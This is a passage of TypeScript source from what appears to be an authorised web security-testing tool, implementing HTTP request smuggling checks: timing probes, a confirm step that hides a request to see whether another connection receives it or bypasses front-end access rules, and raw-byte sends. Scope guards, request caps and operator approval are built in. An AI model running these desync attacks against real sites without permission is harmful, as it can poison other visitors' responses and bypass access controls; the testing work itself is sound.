    const file = path.join(dir, `http-${String(seq ?? 0).padStart(2, "0")}-RAW-${at.replace(/[:.]/g, "-")}.json`);
    const a = o.answer;
    fs.writeFileSync(
      file,
      `${JSON.stringify(
        {
          at,
          check: checkId,
          // RAW is no method: such a request cannot be sent again by the normal tools.
          request: { method: "RAW", url: o.shown ?? p.url, account: null, headers: {}, body: show(o.sent, 20_000) },
          note: p.note ?? null,
          response: a ? { status: a.status, statusText: "", headers: a.headers, bytes: a.bytes, truncated: a.body.length > 200_000, sha256: createHash("sha256").update(a.body).digest("hex"), body: maskBody(a.body.slice(0, 200_000), { level: "evidence" }) } : null,
          error: null,
          raw: { action: p.action, technique: p.technique ?? null, variant, verdict: o.verdict, hidden: o.hidden ?? null, call: p, sent: o.sent.toString("latin1"), steps, ...(o.more ?? {}) },
        },
        null,
        2,
      )}\n`,
      { mode: 0o600 },
    );
    return file;
  };
  const tell = (text: string[], file: string): string => [...text, ...steps.map(line), `Requests used: ${requestsUsed(checkId)}/${requestCap(scope)}`, `Evidence: ${file}`].join("\n");

  try {
    // ---- timing ----------------------------------------------------------------------------------
    if (p.action === "probe") {
      if (actsOnGet(url)) return no(`The probe is a POST, and ${url.pathname} sounds like an action: choose a page that only shows something, such as /.`);
      const list: Technique[] = p.over === "h2" ? ["H2.CL", "H2.TE"] : ["CL.TE", "TE.CL"];
      if (left() < 4) return no(`Only ${left()} requests are left for this check; a probe needs 4, and 10 when it finds a sign.`);
      const slow = (g: Got): boolean => (!g.answer && !g.closed) || (g.ms > ms * 0.6 && [408, 500, 502, 503, 504].includes(g.answer?.status ?? 0));
      const said: string[] = [];
      let sign: Technique | undefined;
      let sent = Buffer.alloc(0) as Buffer;
      let last: Got | undefined;
      // The order matters: where CL.TE holds, the question for TE.CL would leave a byte for somebody else.
      for (const t of list) {
        const q = make.timing(t);
        const c = await single(q.control, "POST", `${t} control, well framed`);
        sent = textOf(q.ask);
        last = c;
        if (slow(c)) {
          said.push(`${t}: no result, the well-framed request gets no quick answer either.`);
          continue;
        }
        if (!c.answer) {
          said.push(`${t}: the server closes on the well-framed request${c.error ? ` (${c.error})` : ""}. Nothing to find with this variant.`);
          continue;
        }
        const a = await single(q.ask, "POST", `${t} question`, false);
        last = a.answer ? a : c;
        if (!slow(a)) {
          said.push(`${t}: no sign${a.answer && a.answer.status === 400 && c.answer.status === 400 ? "; the server refuses both lengths together (400)" : ""}.`);
          continue;
        }
        if (q.alone && left() >= 1 && slow(await single(q.alone, "POST", `${t} the same with one length only`, false))) {
          said.push(`${t}: no sign, it also waits when only one length is given.`);
          continue;
        }
        if (left() < 2) {
          said.push(`${t}: it waited once. Not repeated: no requests left.`);
          continue;
        }
        const again = [await single(q.control, "POST", `${t} control again`), await single(q.ask, "POST", `${t} question again`, false)];
        if (again[0].answer && !slow(again[0]) && slow(again[1])) {
          sign = t;
          said.push(`${t}: SIGN. Twice the server waits for more, and twice it answers the well-framed request at once. Front and back seem to read the length differently.`);
          break;
        }
        said.push(`${t}: no steady result, it waited once and not again.`);
      }
      const file = save({ verdict: sign ? "timing" : "none", sent, answer: last?.answer, more: { sign: sign ?? null } });
      return {
        ok: true,
        verdict: sign ? "timing" : "none",
        evidence: file,
        text: tell([...said, sign ? (mayHide ? `A sign is no proof. Next: confirm with technique ${sign}${variant === "plain" ? "" : ` and variant ${variant}`}.` : `A sign is no proof, and the proof needs a hidden request, which could reach a visitor. End with PARTIAL and NEED: operator: scope --raw full.`) : "", ""].filter(Boolean), file),
      };
    }

    // ---- a hidden request and our own next one ---------------------------------------------------
    if (p.action === "confirm") {
      const t = p.technique;
      if (!t || !TECHNIQUES.includes(t)) return no(`confirm needs technique: ${TECHNIQUES.join(", ")}`);
      if (actsOnGet(url)) return no(`The outer request is a POST, and ${url.pathname} sounds like an action: choose a page that only shows something, such as /.`);
      if (!mayHide) return no("BLOCKED by scope-guard: a hidden request may reach a visitor of the site, so it needs the operator's yes for this run (scope --raw full) or a test host. Probe the timing instead, and end with NEED: operator: scope --raw full.");
      const hidden = p.hidden?.trim() || "/robots.txt";
      const follow = p.follow?.trim() || `${url.pathname}${url.search}`;
      if (!/^\/[^\s]*$/.test(hidden) || !/^\/[^\s]*$/.test(follow)) return no("hidden and follow are paths on this host, such as /robots.txt");
      if (hidden === follow) return no("the hidden page must be another one than the page our next request asks for");
      if (used(dir) >= HIDDEN_PER_CHECK) return no(`This check had its ${HIDDEN_PER_CHECK} tests with hidden requests.`);
      const over2 = t.startsWith("H2");
      const { attack, control } = make.hiding(t, hidden);
      const next = make.get(follow, over2);
      const d = pass(attack);
      pass(next);
      const per = d.requests + 1;
      const cost = 8 + 5 * per;
      if (left() < cost) return no(`Only ${left()} requests are left for this check; confirm needs up to ${cost}.`);

      const direct = (await single(make.get(hidden, over2), "GET", `${hidden} asked for directly`)).answer;
      /** The outer request, then our next one on the same or on another connection. */
      const pair = async (o: Out, other: boolean, what: string, n: number): Promise<{ first: Got; second: Got; early: boolean }> => {
        const r = await turn(n, async () => {
          const open = (): Promise<Wire | Wire2> => (over2 ? Wire2.open(url, ms) : Wire.open(url, ms));
          const a = await open();
          // The second visitor is there before the attack, as a real one would be. Open it inside the try, so a is closed even if it fails.
          let b = a;
          try {
            if (other) b = await open();
            const ask = async (w: Wire | Wire2, q: Out, method: string): Promise<Got> => (w instanceof Wire ? (w.write(q.h1!), w.answer(method, ms)) : w.ask(q.h2!.headers, q.h2!.body, ms));
            const first = await ask(a, o, "POST");
            // An answer nobody asked for yet: the server itself read the rest as a request.
            const early = a instanceof Wire && Boolean(first.answer) && (await a.more(400));
            const second = await ask(b, next, "GET");
            return { first, second, early };
          } finally {
            a.close();
            if (b !== a) b.close();
          }
        });
        healthy(r.second.answer);
        steps.push({ what, status: r.second.answer?.status ?? 0, ms: r.second.ms, bytes: r.second.answer?.bytes ?? 0, ...(r.second.answer ? {} : { note: !r.first.answer ? "the outer request got no answer" : r.second.closed ? "the connection was closed after the first answer" : "no answer" }) });
        return r;
      };
      const normal = [await pair(control, false, "control 1: our next request", 2), await pair(control, false, "control 2: our next request", 2)];
      const n1 = normal[0].second.answer ?? normal[1].second.answer ?? (await single(next, "GET", `${follow} on its own`)).answer;
      if (!n1 || (normal[0].second.answer && normal[1].second.answer && !alike(normal[0].second.answer, normal[1].second.answer))) {
        const file = save({ verdict: "unclear", sent: textOf(attack), answer: n1, hidden });
        return { ok: true, verdict: "unclear", evidence: file, text: tell([`No result: ${n1 ? "the page changes from one request to the next, so a difference says nothing. Choose a steadier one with follow." : "our own next request gets no answer even without an attack."}`], file) };
      }
      let deaf = true;
      if (alike(direct, n1)) {
        const file = save({ verdict: "unclear", sent: textOf(control), answer: n1 });
        return { ok: true, verdict: "unclear", evidence: file, text: tell([`No result: ${hidden} shows the same as ${follow}, so their answers cannot be told apart. Choose another hidden page.`], file) };
      }
      const look = async (other: boolean, i: number): Promise<{ took: Took; answer?: RawAnswer }> => {
        const r = await pair(attack, other, `attack ${other ? "then another connection" : "then the same connection"} ${i}: our next request`, per);
        if (r.first.answer) deaf = false;
        const took = r.early ? "none" : judge(r.second.answer, n1, direct);
        steps[steps.length - 1].took = took;
        if (r.early) steps[steps.length - 1].note = "the server answered twice before our next request: it reads the rest as a request of ours (pipelining)";
        return { took, answer: r.second.answer };
      };
      const hit = (x: { took: Took }): boolean => x.took === "hidden" || x.took === "bypass";
      out = { sent: textOf(attack), hidden };
      const own = [await look(false, 1), await look(false, 2)];
      // Up to three tries on another connection: the front may hand our second visitor another line to the back.
      const cross: Array<{ took: Took; answer?: RawAnswer }> = [];
      while (cross.length < 3 && cross.filter(hit).length < 2 && 2 - cross.filter(hit).length <= 3 - cross.length) cross.push(await look(true, cross.length + 1));
      const crossHits = cross.filter(hit);
      // A site that began to refuse or to change while we asked explains every difference by itself.
      const after = (await pair(control, !normal[0].second.answer, "control 3, at the end: our next request", 2)).second.answer;
      const steady = alike(after, n1);
      // Only a hit on ANOTHER connection proves smuggling: a change on our own connection alone is just pipelining (own).
      const verdict: RawVerdict = !steady ? "unclear" : crossHits.length >= 2 ? (crossHits.some((x) => x.took === "hidden") ? "cross" : "bypass") : own.every((x) => x.took !== "normal" && x.took !== "none") ? "own" : "none";
      const shown = (crossHits.length >= 2 ? cross : own).find(hit) ?? own.find((x) => x.answer);
      const file = save({ verdict, sent: textOf(attack), answer: shown?.answer, hidden, shown: new URL(follow, url).toString(), more: { follow, over: over2 ? "HTTP/2" : "HTTP/1.1", next: textOf(next).toString("latin1"), control: textOf(control).toString("latin1"), normal: brief(n1), direct: brief(direct) } });
      const say: Record<string, string> = {
        cross: `PROVEN: a request on another connection got the answer of our hidden ${hidden}, ${cross.filter(hit).length} of ${cross.length} times. Front and back read the length differently, and another visitor's request can be answered with what we choose. check_proof: kind desync, this file as attack and control, marker ${hidden}.`,
        bypass: `PROVEN: a request on another connection reached ${hidden}, which the front refuses directly (${direct?.status}), and got ${shown?.answer?.status}, ${crossHits.length} of ${cross.length} times. The front's access rule is bypassed through the desync. check_proof: kind desync, this file as attack and control, marker ${hidden}.`,
        own: `SIGN ONLY: our next request on the same connection is changed, but never one on another connection. One server that reads leftovers as the next request looks the same, and then nobody else is touched. Not a finding by itself: try a page the front refuses as hidden, or end with PARTIAL.`,
        none: deaf ? "No sign: the server refuses the outer request or never answers it, so nothing was hidden behind it. Another variant may get through." : "No sign: our next request gets its own page.",
        unclear: "No result: at the end the site no longer answers our plain request as it did at first. It may be blocking us, and then a difference says nothing.",
      };
      return { ok: true, verdict, evidence: file, text: tell([say[verdict]], file) };
    }

    // ---- bytes of the worker ---------------------------------------------------------------------
    if (p.action !== "send") return no("action is probe, confirm or send");
    let raw = String(p.raw ?? "");
    const mine = `${researchHeader().name}: ${researchHeader().value}`;
    raw = raw.replaceAll("{{header}}", mine).replaceAll("{{host}}", url.host);
    // Every request carries the program's header. In the head it changes no length, and "As sent" shows it.
    const first = /^\s*[^\r\n]+(\r\n|\n|\r)/.exec(raw);
    if (!first) return no("the bytes hold no line end, so no server would answer; write line ends as \\r\\n");
    const named = raw.slice(0, headEnd(raw)?.at ?? raw.length).split(/\r\n|\n|\r/).some((l) => l.toLowerCase().startsWith(`${researchHeader().name.toLowerCase()}:`));
    if (!named) raw = `${first[0]}${mine}${first[1]}${raw.slice(first[0].length)}`;
    const bytes = toBytes(raw);
    const d = checkRaw(bytes, url, scope, mayHide);
    const how = ["As sent:", show(bytes), ...readings(bytes)];
    if (d.refused) return no(`BLOCKED by scope-guard: ${d.refused}\n${how.slice(2).join("\n")}`);
    // Without the operator's yes, bytes whose framing two servers can read differently are refused: a front and a back that
    // disagree hand the next visitor whatever one of them left over. That is the whole of a desync, request line or not.
    if (!mayHide) {
      const head = toBytes(raw).toString("latin1").slice(0, headEnd(raw)?.at ?? raw.length);
      const cls = [...head.matchAll(/^[^\n:]*content-length[^\n:]*:[ \t]*(\d+)/gim)].map((m) => m[1]);
      const ambiguous =
        (/^[^\n:]*transfer-encoding/im.test(head) && cls.length > 0) ? "it has both Content-Length and Transfer-Encoding"
        : new Set(cls).size > 1 ? "it has Content-Length headers that disagree"
        : how.some((r) => r.startsWith("By chunks") && /broken or not finished/.test(r)) ? "its chunked body is broken or unfinished"
        : "";
      if (ambiguous) return no(`BLOCKED by scope-guard: ${ambiguous}, so a front and a back server can read where it ends differently and hand the rest to another visitor. That needs the operator's yes for this run (scope --raw full) or a test host.\n${how.slice(2).join("\n")}`);
    }
    if (p.dry) return { ok: true, text: ["Not sent.", ...how].join("\n") };
    if (d.hidden.length && used(dir) >= HIDDEN_PER_CHECK) return no(`This check had its ${HIDDEN_PER_CHECK} tests with hidden requests.`);
    // What is left over is taken by our own next request, not by somebody else's.
    const follow = p.follow?.trim() || (d.hidden.length ? `${url.pathname}${url.search}` : "");
    if (follow && !/^\/[^\s]*$/.test(follow)) return no("follow is a path on this host, such as /");
    const next = follow ? make.get(follow, false) : undefined;
    if (next) pass(next);
    if (left() < d.requests + (next ? 1 : 0)) return no(`Only ${left()} requests are left for this check.`);
    const method = words(raw)[0]?.toUpperCase() ?? "GET";
    const got = await turn(d.requests + (next ? 1 : 0), async () => {
      const w = await Wire.open(url, ms);
      const all: Array<{ what: string; got: Got }> = [];
      try {
        w.write(bytes);
        all.push({ what: "answer 1", got: await w.answer(method, ms) });
        while (all.length < 4 && all[all.length - 1].got.answer && (await w.more(400))) all.push({ what: `answer ${all.length + 1}, before our next request`, got: await w.answer("GET", 1000) });
        if (next) {
          w.write(next.h1!);
          all.push({ what: `our next request ${follow}`, got: await w.answer("GET", ms) });
        }
        return all;
      } finally {
        w.close();
      }
    });
    healthy(got.find((x) => x.got.answer)?.got.answer);
    for (const g of got) steps.push({ what: g.what, status: g.got.answer?.status ?? 0, ms: g.got.ms, bytes: g.got.answer?.bytes ?? 0, ...(g.got.answer ? {} : { note: g.got.closed ? `closed without an answer${g.got.error ? ` (${g.got.error})` : ""}` : "no answer, the server waits" }) });
    const last = [...got].reverse().find((x) => x.got.answer)?.got.answer;
    const file = save({ verdict: "none", sent: bytes, answer: last, hidden: d.hidden[0], more: { answers: got.map((g) => ({ what: g.what, ...brief(g.got.answer) })) } });
    const body = got.filter((g) => g.got.answer).map((g) => `--- ${g.what}: HTTP ${g.got.answer!.status}\n${Object.entries(g.got.answer!.headers).slice(0, 12).map(([k, v]) => `${k}: ${v}`).join("\n")}\n\n${g.got.answer!.body.slice(0, 2500)}`);
    return { ok: true, verdict: "none", evidence: file, text: tell([...how, ""], file) + `\n${body.join("\n")}` };
  } catch (e) {
    if (e instanceof Refused) {
      if (out) save({ verdict: "unclear", ...out });
      return no(e.message);
    }
    if (out) save({ verdict: "unclear", ...out });
    return no(`The request did not go through: ${e instanceof Error ? e.message : e}`);
  }
}

const brief = (a: RawAnswer | undefined): { status: number; bytes: number; body: string } | null => (a ? { status: a.status, bytes: a.bytes, body: a.body.slice(0, 2000) } : null);

/** Tests with hidden requests this check had. */
function used(dir: string): number {
  if (!fs.existsSync(dir)) return 0;
  return fs.readdirSync(dir).filter((f) => {
    if (!/^http-\d+-RAW-.*\.json$/.test(f)) return false;
    try {
      return Boolean((JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")) as { raw?: { hidden?: string | null } }).raw?.hidden);
    } catch {
      return true;
    }
  }).length;
}

